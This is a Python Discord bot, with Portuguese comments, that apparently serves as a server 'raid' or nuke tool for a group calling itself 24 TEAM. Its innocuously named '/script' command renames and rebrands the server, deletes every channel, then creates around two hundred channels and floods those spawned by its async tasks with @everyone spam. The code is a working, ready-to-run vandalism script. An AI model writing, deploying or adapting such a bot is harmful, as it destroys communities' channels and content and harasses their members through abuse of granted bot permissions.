import asyncio
import discord
import os
import io
from discord.ext import commands

# CONFIGURAÇÕES DO BOT

QUANTIDADE_CANAIS = 100
QUANTIDADE_MENSAGENS = 100

FRASE = r"""# 24 TEAM ON THE TOP @everyone 
==========================================================

     ____  _  _     _____ _____    _    __  __
    |___ \| || |   |_   _| ____|  / \  |  \/  |
      __) | || |_    | | |  _|   / _ \ | |\/| |
     / __/|__   _|   | | | |___ / ___ \| |  | |
    |_____|  |_|     |_| |_____/_/   \_\_|  |_|

                  [ 24 TEAM ]

          >>> ONE TEAM - ONE FAMILY <<<


### with love, crito :)"""
PNG = "https://i.pinimg.com/736x/5d/da/93/5dda93774a397a01b03e9a6f5c04205e.jpg"

intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents)

# Comando /script



@bot.tree.command(
    name="script",
    description="."
)
async def script(
    interaction: discord.Interaction,
):

    
    
    await interaction.response.defer(ephemeral=True)

    servidor = interaction.guild

    # Alterar nome, foto e banner
    with open("icone.png", "rb") as arquivo_icone:
        icone = arquivo_icone.read()

    with open("banner.png", "rb") as arquivo_banner:
        banner = arquivo_banner.read()

    await servidor.edit(
        name="r̶a̶i̶d̶-̶b̶y̶-̶2̶4̶t̶e̶a̶m̶",
        icon=icone,
        banner=banner
    )

    # Apagar todos os canais
    for canal in servidor.channels:
        await canal.delete()

    nome_canal = "881416-๓๓รᏋ๓ค๔คห-769ฬ๓๓"

    novos_canais = []

    for i in range(QUANTIDADE_CANAIS):
        canal = await interaction.guild.create_text_channel(nome_canal)
        novos_canais.append(canal)

      # Criar tarefas de criação e envio
    tarefas = []

    async def criar_e_enviar():
        canal = await servidor.create_text_channel(nome_canal)

        envios = [
            canal.send(content=f"{FRASE}\n{PNG}")
            for _ in range(QUANTIDADE_MENSAGENS)
        ]

        await asyncio.gather(*envios)

    for i in range(QUANTIDADE_CANAIS):
        tarefas.append(asyncio.create_task(criar_e_enviar()))

    await asyncio.gather(*tarefas)

    try:
        await interaction.followup.send(
            "Canais criados e mensagens enviadas.",
            ephemeral=True
        )

    except Exception as e:
        print(f"Erro ao enviar mensagem: {e}")


# Conectar bot



@bot.event
async def on_ready():
    latencia = bot.latency * 1000

    await bot.change_presence(
        activity=discord.Game(
            name=f"Latência: {latencia:.0f} ms"
        )
    )

    print(f"Bot conectado como {bot.user}")

    comandos = await bot.tree.sync()
    print(f"{len(comandos)} comandos sincronizados!")

    servidor = bot.get_guild(1574160377619554455)

    if servidor is None:
        print("Servidor não encontrado!")
        return

    canal = servidor.get_channel(1580694028687646801)

    if canal is None:
        print("Canal de voz não encontrado!")
        return

    if servidor.voice_client is None:
        await canal.connect()
        print("24 joined into the voice channel.")


print(r"""
==========================================================

     ____  _  _     _____ _____    _    __  __
    |___ \| || |   |_   _| ____|  / \  |  \/  |
      __) | || |_    | | |  _|   / _ \ | |\/| |
     / __/|__   _|   | | | |___ / ___ \| |  | |
    |_____|  |_|     |_| |_____/_/   \_\_|  |_|

                  [ 24 TEAM ]

          >>> ONE TEAM - ONE FAMILY <<<

==========================================================
""")


TOKEN = os.getenv("DISCORD_TOKEN")

bot.run(TOKEN)
